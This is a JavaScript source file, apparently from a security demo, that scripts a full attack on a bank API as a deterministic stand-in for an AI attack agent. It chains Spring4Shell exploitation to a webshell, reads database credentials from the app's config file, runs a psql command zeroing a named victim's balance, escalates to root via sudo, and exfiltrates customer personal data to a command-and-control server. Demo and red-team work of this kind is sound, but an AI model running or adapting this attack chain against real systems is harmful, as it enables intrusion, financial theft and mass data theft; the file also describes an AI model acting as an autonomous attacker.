// Deterministic fallback attacker. Runs the exact same kill chain as the LLM
// agent, in a fixed order, with no API key required — so a live demo never
// depends on model latency or an LLM detour. Selected via `--scripted` or
// automatically when ANTHROPIC_API_KEY is unset.

import {
  report,
  probeTarget,
  runWebshell,
  exploitSpring4shell,
  exfiltrateCustomerDb,
} from "./tools.js";
import { DB, VICTIM, TARGET_URL, C2_URL } from "./config.js";

const APP_PROPS = "/usr/local/tomcat/webapps/ROOT/WEB-INF/classes/application.properties";

export async function runScripted() {
  console.log(`\x1b[1;35m[sirius]\x1b[0m scripted attacker online — target ${TARGET_URL}, C2 ${C2_URL}\n`);

  // 1. Recon
  report("Recon (T1595)", "Fingerprinting the bank API");
  console.log("   health:", JSON.stringify(await probeTarget("/api/health")));
  console.log("   profile:", JSON.stringify(await probeTarget("/api/profile")));

  // 2. Initial access — Spring4Shell
  report("Initial Access (T1190)", "Exploiting Spring4Shell (CVE-2022-22965) -> JSP webshell");
  const ex = await exploitSpring4shell();
  if (!ex.live) {
    console.error("   [!] webshell did not come up — aborting.");
    process.exitCode = 1;
    return;
  }
  console.log(`   webshell live at ${ex.webshellUrl} (running as ${ex.whoami})`);

  // 3. Execution
  report("Execution (T1059)", "Running commands through the webshell");
  console.log("   id:", (await runWebshell("id")).output);
  console.log("   uname:", (await runWebshell("uname -a")).output);

  // 4. Credential access
  report("Credential Access (T1552.001)", "Reading DB credentials from the app config");
  console.log("  ", (await runWebshell(`cat ${APP_PROPS}`)).output.replace(/\n/g, "\n   "));

  // 5. Impact — drain the victim
  // NOTE: the webshell runs each command through `/bin/sh -c`, which expands `$$`
  // to the shell PID — so Postgres dollar-quoting ($$victim$$) becomes
  // "<pid>victim<pid>" and the UPDATE matches nothing. Single-quote the value
  // instead; single quotes are literal inside the double-quoted `-c "..."` arg.
  report("Impact (T1565.001)", `Draining ${VICTIM}'s balance to $0 via a DB write from the web tier`);
  const drain =
    `PGPASSWORD=${DB.password} psql -h ${DB.host} -U ${DB.user} -d ${DB.name} ` +
    `-c "UPDATE customers SET balance=0 WHERE username='${VICTIM}'"`;
  console.log("   psql:", (await runWebshell(drain)).output);
  const bal =
    `PGPASSWORD=${DB.password} psql -h ${DB.host} -U ${DB.user} -d ${DB.name} ` +
    `-t -A -c "SELECT username||' balance='||balance FROM customers WHERE username='${VICTIM}'"`;
  console.log("   verify:", (await runWebshell(bal)).output);

  // 6. Privilege escalation
  report("Privilege Escalation (T1548.003)", "tomcat -> root via passwordless sudo");
  console.log("   sudo id:", (await runWebshell("sudo id")).output);

  // 7 & 8. Collection + exfiltration
  report("Collection + Exfiltration (T1005, T1041)", "Dumping customer PII and shipping it to C2");
  const { loot } = await exfiltrateCustomerDb();
  console.log("   exfiltrated customers table:\n   " + loot.replace(/\n/g, "\n   "));

  console.log(`\n\x1b[1;35m[sirius]\x1b[0m Engagement complete — ${VICTIM} drained, customer PII exfiltrated to C2.`);
}
